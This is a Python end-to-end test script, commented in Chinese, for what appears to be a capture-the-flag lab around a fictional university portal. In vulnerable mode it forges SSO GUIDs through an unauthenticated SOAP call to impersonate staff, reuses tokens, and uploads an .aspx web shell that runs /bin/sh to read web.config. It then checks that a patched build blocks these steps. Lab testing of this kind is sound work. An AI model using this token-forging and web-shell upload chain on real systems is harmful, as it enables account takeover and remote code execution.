#!/usr/bin/env python3
"""端對端測試，由 tests/run.sh 在 toolbox 容器內執行（需 SSO_CAPTCHA=false）。"""

import argparse
import os
import re
import sys
import uuid

import requests
from bs4 import BeautifulSoup

DOMAIN = os.environ.get("LAB_DOMAIN", "nclu.yuan-tw.net")
WWW = f"https://www.{DOMAIN}"
SSO = f"https://sso.{DOMAIN}"
ACADE = f"https://acade.{DOMAIN}"
SPACE = f"https://ccsys.{DOMAIN}/GA/Space"
STUDENT = ("b11305018", os.environ["LAB_STUDENT_PASSWORD"])
SECOPS = ("hsiehml", os.environ["LAB_SECOPS_PASSWORD"])
FLAG_RE = re.compile(r"NCLU\{[^}<\s]+\}")
MINT = """<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>
<GetGUIDValue xmlns="http://tempuri.org/"><strUserId>{u}</strUserId></GetGUIDValue></soap:Body></soap:Envelope>"""

results = []


def check(name, cond, detail=""):
    results.append(cond)
    print(f"  [{'PASS' if cond else 'FAIL'}] {name}" + (f" — {detail}" if detail and not cond else ""))


def hidden_fields(html):
    soup = BeautifulSoup(html, "html.parser")
    return {i["name"]: i.get("value", "") for i in soup.select("input[type=hidden][name]")}


def sso_login(user, pw):
    s = requests.Session()
    page = s.get(f"{SSO}/Portal/Login.aspx")
    data = hidden_fields(page.text) | {"txtUserID": user, "txtPassword": pw, "btnLogin": "登入"}
    r = s.post(f"{SSO}/Portal/Login.aspx", data=data, allow_redirects=False)
    return s, r


def mint(user):
    r = requests.post(f"{SSO}/SSOWS/SSOGUID.asmx", data=MINT.format(u=user).encode(),
                      headers={"Content-Type": "text/xml; charset=utf-8", "SOAPAction": '"http://tempuri.org/GetGUIDValue"'})
    m = re.search(r"<GetGUIDValueResult>([^<]+)<", r.text)
    return (m.group(1) if m else None), r


def acade_guid_login(guid, session=None):
    s = session or requests.Session()
    r = s.get(f"{ACADE}/NCLU/Login.aspx", params={"GUID": guid}, allow_redirects=False)
    ok = "MainFrame.aspx" in r.text and ".ASPXAUTH" in r.headers.get("Set-Cookie", "")
    alert = re.search(r"alert\('([^']+)'\)", r.text)
    return s, r, ok, (alert.group(1) if alert else None)


def crawl(s):
    """從選單出發，只用 GET 走過站內 .aspx 頁面（最多 60 頁），回傳旗標與各選單頁狀態碼。"""
    from html import unescape
    from urllib.parse import urljoin
    found, texts, seen = set(), {}, set()
    menu = s.get(f"{ACADE}/NCLU/Menu.aspx").text
    queue = [urljoin(f"{ACADE}/NCLU/", h) for h in re.findall(r'href="([^"]+\.aspx)"', menu) if "Logout" not in h]
    menu_urls = set(queue)
    while queue and len(seen) < 60:
        url = queue.pop(0)
        if url in seen or "Logout" in url or "DownloadFile" in url:
            continue
        seen.add(url)
        r = s.get(url)
        if url in menu_urls:
            texts[url.rsplit("/NCLU/", 1)[1]] = r.status_code
        found |= set(FLAG_RE.findall(r.text))
        for h in re.findall(r'href="([^"#]+\.aspx[^"]*)"', r.text):
            nxt = urljoin(url, unescape(h))
            if nxt.startswith(ACADE) and nxt not in seen:
                queue.append(nxt)
    return found, texts


def space_login(guid):
    s = requests.Session()
    r = s.get(f"{SPACE}/login.aspx", params={"GUID": guid}, allow_redirects=False, timeout=30)
    ok = r.status_code == 302 and "Default.aspx" in r.headers.get("Location", "") and "ASP.NET_SessionId" in s.cookies
    alert = re.search(r"alert\('([^']+)'\)", r.text)
    return s, ok, (alert.group(1) if alert else None)


def space_upload(s, name, content):
    """回傳（swal 訊息, 存檔名稱或 None）；沒有上傳表單時回傳（None, None）。"""
    page = s.get(f"{SPACE}/M050.aspx", timeout=30)
    soup = BeautifulSoup(page.text, "html.parser")
    form = soup.find("form", enctype=re.compile("multipart"))
    file_input = form.find("input", type="file") if form else None
    if not file_input:
        return None, None
    data = {i["name"]: i.get("value", "") for i in form.find_all("input") if i.get("name") and i.get("type", "text") in ("hidden", "text")}
    for k in data:
        if k.endswith("$txtTitle"):
            data[k] = "e2e 測試文件"
        if k.endswith("$Edit_Status"):
            data[k] = "New"
    btn = form.find("input", attrs={"name": re.compile(r"But_Upload$")})
    data[btn["name"]] = btn.get("value", "")
    r = s.post(f"{SPACE}/M050.aspx", data=data, files={file_input["name"]: (name, content.encode(), "application/octet-stream")}, timeout=60)
    msg = re.search(r"swal\('([^']+)'\)", r.text)
    hid = BeautifulSoup(r.text, "html.parser").find("input", attrs={"name": re.compile(r"Hid_FN$")})
    saved = hid.get("value") if hid else None
    return (msg.group(1) if msg else None), (saved if saved and saved.endswith(".aspx") else None)


SHELL = """<%@ Page Language="C#" %><%@ Import Namespace="System.Diagnostics" %>
<script runat="server">void Page_Load(object s, EventArgs e) {
var psi = new ProcessStartInfo("/bin/sh", "-c \\"grep SystemTag web.config\\"");
psi.WorkingDirectory = Server.MapPath("~/"); psi.RedirectStandardOutput = true; psi.UseShellExecute = false;
Response.Write(Process.Start(psi).StandardOutput.ReadToEnd()); }</script>"""


def space_vulnerable():
    print("場地借用系統：GUID 登入 → M050 上傳 → 伺服器端執行")
    _, ok, alert = space_login("AAAA")
    check("格式錯誤 → GUID資料型態錯誤!", not ok and alert == "GUID資料型態錯誤!", str(alert))
    _, ok, alert = space_login(str(uuid.uuid4()))
    check("隨機 GUID → Timeout Error!", not ok and alert == "Timeout Error!", str(alert))
    stu, ok, _ = space_login(mint("b11305018")[0])
    check("學生可登入場地借用系統", ok)
    check("學生沒有 M050 上傳表單", space_upload(stu, "x.pdf", "%PDF-1.4")[1] is None and space_upload(stu, "x.pdf", "%PDF-1.4")[0] is None)
    s, ok, alert = space_login(mint("yangsh")[0])
    check("以教職員 GUID 登入（302 + ASP.NET_SessionId）", ok, str(alert))
    msg, probe = space_upload(s, "probe.aspx", "xqzz<%=7*6%>xqzz")
    check("上傳 .aspx 成功並保留副檔名", msg == "已存檔完成!!" and probe is not None, f"{msg} {probe}")
    body = s.get(f"{SPACE}/Documents/{probe}", timeout=90).text if probe else ""
    check("探針回傳 xqzz42xqzz（伺服器端執行）", body == "xqzz42xqzz", repr(body[:80]))
    _, shell = space_upload(s, "faq.aspx", SHELL)
    out = s.get(f"{SPACE}/Documents/{shell}", timeout=90).text if shell else ""
    flags = set(FLAG_RE.findall(out))
    check("webshell 讀到 web.config 的 SystemTag 旗標", len(flags) == 1, out[:200])
    listing = s.get(f"{SPACE}/S030.aspx", timeout=30).text
    check("上傳的檔案出現在借用辦法清單", probe is not None and probe in listing)


def space_patched():
    print("場地借用系統：修補模式")
    for user, pw in (STUDENT, SECOPS):
        s, r = sso_login(user, pw)
        r = s.get(f"{SSO}/Portal/Launch.aspx", params={"sys": "SPACE"}, allow_redirects=False)
        m = re.search(r"GUID=([0-9a-f-]{36})", r.headers.get("Location", ""))
        check(f"{user} 由入口進入場地借用系統（302 帶 GUID）", r.status_code == 302 and m is not None, r.headers.get("Location", ""))
        if not m:
            continue
        sp, ok, alert = space_login(m.group(1))
        check(f"{user} 以入口簽發的 GUID 登入", ok, str(alert))
        _, ok2, alert2 = space_login(m.group(1))
        check(f"{user} 同一個 GUID 第二次使用失敗", not ok2 and alert2 == "Timeout Error!", str(alert2))
        if user == SECOPS[0]:
            msg, _ = space_upload(sp, "x.pdf", "%PDF-1.4")
            check("非事務組教職員沒有 M050 上傳表單", msg is None)
        else:
            listing = sp.get(f"{SPACE}/S030.aspx", timeout=30).text
            old = re.findall(r"Documents/([0-9a-z]+\.aspx)", listing)
            for f in old[:3]:
                body = sp.get(f"{SPACE}/Documents/{f}", timeout=60).text
                executed = "xqzz42xqzz" in body or FLAG_RE.search(body) is not None
                check(f"先前上傳的 {f} 不再被執行", not executed, body[:80])


def legit_flow():
    print("合法流程：學生由校務單一入口進入教務系統")
    s, r = sso_login(*STUDENT)
    check("Portal 登入成功轉址", r.status_code == 302 and "Default.aspx" in r.headers.get("Location", ""), str(r.status_code))
    home = s.get(f"{SSO}/Portal/Default.aspx")
    check("系統磚有教務系統", "教務系統" in home.text)
    r = s.get(f"{SSO}/Portal/Launch.aspx", params={"sys": "ACADE"}, allow_redirects=False)
    loc = r.headers.get("Location", "")
    m = re.search(r"GUID=([0-9a-f-]{36})", loc)
    check("Launch 302 帶 GUID 到教務系統", r.status_code == 302 and m and loc.startswith(ACADE), loc)
    guid = m.group(1)
    a, r, ok, alert = acade_guid_login(guid)
    check("教務系統以 GUID 登入", ok, alert or str(r.status_code))
    flags, pages = crawl(a)
    check("學生選單頁面都可開啟", all(c == 200 for c in pages.values()), str(pages))
    check("學生看不到任何旗標", not flags, str(flags))
    check("學生進不了成績更正紀錄", a.get(f"{ACADE}/NCLU/REG/Corrections.aspx").status_code == 403)
    check("學生進不了系統參數", a.get(f"{ACADE}/NCLU/SYS/Params.aspx").status_code == 403)
    return guid


def oracles():
    print("錯誤回應差異")
    _, r, ok, alert = acade_guid_login("AAAA")
    check("格式錯誤 → GUID資料型態錯誤!，無 cookie", alert == "GUID資料型態錯誤!" and "Set-Cookie" not in r.headers)
    _, r, ok, alert = acade_guid_login(str(uuid.uuid4()))
    check("隨機 GUID → Timeout Error!，無 cookie", alert == "Timeout Error!" and "Set-Cookie" not in r.headers)


def attack(expect_success):
    print("攻擊：匿名 GetGUIDValue → Login.aspx?GUID=")
    all_flags = set()
    for user in ("linyt", "chenyh"):
        guid, r = mint(user)
        if not expect_success:
            check(f"匿名鑄造 {user} 被拒（SOAP Fault）", guid is None and "Fault" in r.text, r.text[:200])
            forged = str(uuid.uuid4())
            _, _, ok, alert = acade_guid_login(forged)
            check("偽造 GUID 無法登入", not ok)
            continue
        check(f"匿名鑄造 {user} 的 GUID", guid is not None, r.text[:200])
        s, r, ok, alert = acade_guid_login(guid)
        check(f"以 {user} 身分取得 .ASPXAUTH", ok, alert or "")
        flags, _ = crawl(s)
        all_flags |= flags
        s2, _, ok2, _ = acade_guid_login(guid)
        check(f"同一個 GUID 可重複使用（未做一次性檢查）", ok2)
    if expect_success:
        check("取得三面旗標", len(all_flags) == 3, str(all_flags))
        _, _, ok, alert = acade_guid_login(mint("nosuchuser9")[0])
        check("不存在的帳號 → 查無使用者資料!", alert == "查無使用者資料!", str(alert))


def patched_extra(legit_guid):
    print("修補模式：一次性與 issuer 檢查")
    _, _, ok, alert = acade_guid_login(legit_guid)
    check("Portal 發的 GUID 第二次使用失敗", not ok and alert == "Timeout Error!", str(alert))


def blue_team():
    print("藍隊：SSO 管理後台")
    s, r = sso_login(*SECOPS)
    check("hsiehml 登入 Portal", r.status_code == 302, str(r.status_code))
    page = s.get(f"{SSO}/Admin/GuidLog.aspx", params={"issuer": "WS"})
    check("GUID 簽發紀錄可篩出 issuer=WS", page.status_code == 200 and "linyt" in page.text, str(page.status_code))
    stu, _ = sso_login(*STUDENT)
    check("學生進不了 SSO 管理後台", stu.get(f"{SSO}/Admin/Default.aspx").status_code == 403)


def recon():
    print("偵察面")
    reg = requests.get(f"{WWW}/units/AA-REG").text
    check("官網註冊組人員名錄列出 linyt", f"linyt@{DOMAIN}" in reg)
    doc = requests.get(f"{WWW}/docs/sso-integration").text
    check("官網文件提到 SSOGUID.asmx", "SSOGUID.asmx" in doc)
    wsdl = requests.get(f"{SSO}/SSOWS/SSOGUID.asmx?WSDL").text
    check("WSDL 可取得", "GetGUIDValue" in wsdl)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=["vulnerable", "patched"], required=True)
    args = ap.parse_args()
    recon()
    oracles()
    guid = legit_flow()
    attack(expect_success=args.mode == "vulnerable")
    if args.mode == "patched":
        patched_extra(guid)
        space_patched()
    else:
        blue_team()
        space_vulnerable()
    print(f"\n{sum(results)}/{len(results)} 通過")
    return 0 if all(results) else 1


if __name__ == "__main__":
    sys.exit(main())
